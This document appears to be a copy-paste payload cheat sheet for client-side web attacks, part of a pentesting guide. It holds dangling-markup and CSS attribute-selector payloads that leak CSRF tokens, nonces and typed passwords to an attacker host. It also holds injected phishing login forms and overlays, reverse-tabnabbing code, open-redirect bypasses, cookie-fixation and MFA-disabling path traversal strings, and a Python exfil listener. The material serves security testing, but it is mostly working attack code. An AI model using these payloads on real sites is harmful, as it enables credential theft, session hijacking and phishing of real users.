# Payloads & Cheatsheet (copy-paste)

Scoped, safe payloads. Replace `//‹host›` with your own collaborator, `‹…›` with
real values, and demo on your own test accounts. Legend: `‹…›` placeholder · `⚑`
gotcha.

---

## Scriptless HTML injection (`02`, `03` §A)

```html
<!-- dangling-markup secret/token exfil -->
<img src='//‹host›/leak?
<link rel=stylesheet href='//‹host›/leak?
<table background='//‹host›/leak?
<form action='//‹host›/leak'><input name=x value='
<base target='                                  <!-- captures into window name; needs click -->

<!-- base-tag resource repoint (needs base-uri absent) -->
<base href='//‹host›/'>

<!-- injected phishing form (in-origin) -->
<form action='//‹host›/c' method=POST>
  <h3>Session expired — sign in</h3>
  <input name=u placeholder=Email><input name=p type=password placeholder=Password>
  <button>Sign in</button>
</form>

<!-- full-page overlay -->
<div style="position:fixed;inset:0;z-index:99999;background:#fff;padding:3em">‹form above›</div>

<!-- iframe phishing -->
<iframe src='//‹host›/fake-login' style="position:fixed;inset:0;width:100%;height:100%;border:0"></iframe>
<iframe srcdoc='<form action=//‹host›/c method=POST><input name=p type=password><button>Login</button></form>'></iframe>

<!-- scriptless redirect -->
<meta http-equiv=refresh content='0;url=//‹host›/phish'>
```
```
# content/text spoofing
?msg=Your account is locked. Call +1-555-‹attacker› to restore access.

# Reflected File Download (Windows)
https://trusted.example/api/x;/setup.bat?callback=||calc||

# RPO / PRSSI bootstrap (relative stylesheet re-resolution)
https://trusted.example/app/page/
```

---

## CSS injection & exfiltration (`04`, `03` §B)

```css
/* confirm sink */
}*{background:url(//‹host›/css-fire)}/*

/* attribute-selector char-by-char (prefix) */
input[name="csrf"][value^="a"]{background:url(//‹host›/leak?c=a)}
input[name="csrf"][value^="b"]{background:url(//‹host›/leak?c=b)}
/* next round: value^="‹known›a" ... */

/* suffix (meet in the middle) */
input[name="token"][value$="z"]{background:url(//‹host›/s?c=z)}

/* @import recursive staging (one injection drives all rounds) */
@import url(//‹host›/stage);

/* CSP nonce read (where nonce is a readable attribute) */
script[nonce^="a"]{background:url(//‹host›/n?c=a)}

/* font unicode-range presence oracle */
@font-face{font-family:f;src:url(//‹host›/has-A);unicode-range:U+0041}
#secret{font-family:f}

/* ligature + scrollbar width oracle (reads text nodes) */
@font-face{font-family:leak;src:url(//‹host›/font-ab.woff)}
#secret{font-family:leak;white-space:nowrap;overflow-x:auto}
#secret::-webkit-scrollbar{background:url(//‹host›/has-ab)}

/* :valid / value-guess oracle */
input[type=email]:valid{background:url(//‹host›/email-valid)}
input[value="‹guess›"]:focus{background:url(//‹host›/guess-hit)}

/* CSS keylogging (only if framework mirrors typed value to the attribute) */
input#pw[value$="a"]{background:url(//‹host›/k?c=a)}

/* pure-CSS content spoofing / hide real UI */
body::before{content:"Session expired — re-enter password below";display:block;font-size:2em}
#realapp{display:none}
```
⚑ Pick the resource directive your CSP allows: `img-src`→`background:url`,
`font-src`→`@font-face`, `style-src`→`@import`, `connect-src`→fetch-triggering.

---

## Tabnabbing & navigation (`05`, `03` §C)

```js
// reverse tabnabbing (on attacker page opened via target=_blank / window.open without noopener)
if (window.opener) window.opener.location = 'https://trusted-example.evil/login';

// window.name redirect channel (attacker page)
name = '//‹host›/phish'; location = 'https://trusted.example/consumer';
```
```html
<!-- vulnerable patterns to flag -->
<a target=_blank rel=nofollow href=//attacker>…        <!-- no noopener -->
<script>window.open(userUrl)</script>                   <!-- no 'noopener' feature -->
```
```
# client-side open redirect payloads (defeat naive validation; full set in ../open-redirect)
?next=//‹host›/phish
?next=https:/‹host›
?next=/\‹host›
#//‹host›
?next=https://trusted.example@‹host›
?next=https://trusted.example%2F%2F‹host›
?next=javascript:alert(document.domain)        <!-- if accepted → DOM XSS, ../xss -->

# link / form-action hijack
?url=//‹host›/evil        (→ a.href)
?return=//‹host›/collect  (→ form.action; exfiltrates creds + CSRF token)
```

---

## DOM non-XSS sinks (`06`, `03` §D)

```
# CSPT in a fetch path (use encoded traversal)
/api/v1/items/..%2f..%2fuser%2fme
?id=..%2f..%2f..%2fadmin%2fkeys
?report=..%2f..%2faccount%2fmfa%2fdisable     # CSPT2CSRF sensitive sink
..%252f..%252f   (double-encoded when server decodes twice)

# DOM cookie manipulation (source → document.cookie)
#lang=en; path=/; domain=.trusted.example     # inject extra attrs/cookies
#x; Max-Age=0                                   # evict a cookie
#sess=‹attacker-session›; path=/                # session fixation

# storage manipulation (write via source; dangerous read is a later load)
?returnTo=//‹host›/phish       # later: location = localStorage.returnTo
?draft=<img src=x onerror=…>   # later innerHTML → ../xss
```
```html
<!-- postMessage → non-script sink -->
<iframe src="https://trusted.example/widget"
  onload="this.contentWindow.postMessage({url:'//‹host›/phish'},'*')"></iframe>
```
```js
// hashchange data flow (single-link PoC: page#//‹host›)
onhashchange = () => location = location.hash.slice(1);
```

---

## DevTools sink-tracing one-liners (`06`, `09`)

```js
// log every fetch URL
const of=window.fetch; window.fetch=(u,o)=>{console.trace('FETCH',u,o);return of(u,o)};

// log cookie writes
const cd=Object.getOwnPropertyDescriptor(Document.prototype,'cookie');
Object.defineProperty(document,'cookie',{set(v){console.trace('COOKIE',v);return cd.set.call(this,v)},get(){return cd.get.call(this)}});

// log storage writes
const os=Storage.prototype.setItem; Storage.prototype.setItem=function(k,v){console.trace('STORE',k,v);return os.call(this,k,v)};

// log navigation sink writes
['assign','replace'].forEach(m=>{const o=location[m].bind(location);location[m]=(u)=>{console.trace('NAV',m,u);return o(u)}});
```

---

## Minimal exfil listener (your own infra)

```bash
# capture dangling-markup / CSS leak hits (toy; use your real collaborator/logger)
python3 -Ic "from http.server import*;import sys
class H(BaseHTTPRequestHandler):
 def do_GET(s):print('HIT',s.path,dict(s.headers));s.send_response(204);s.end_headers()
HTTPServer(('0.0.0.0',8000),H).serve_forever()"
```
⚑ Use HTTPS (mixed-content blocks `http://` sub-resources from HTTPS pages). Burp
Collaborator / interactsh give you HTTPS + DNS out of the box.
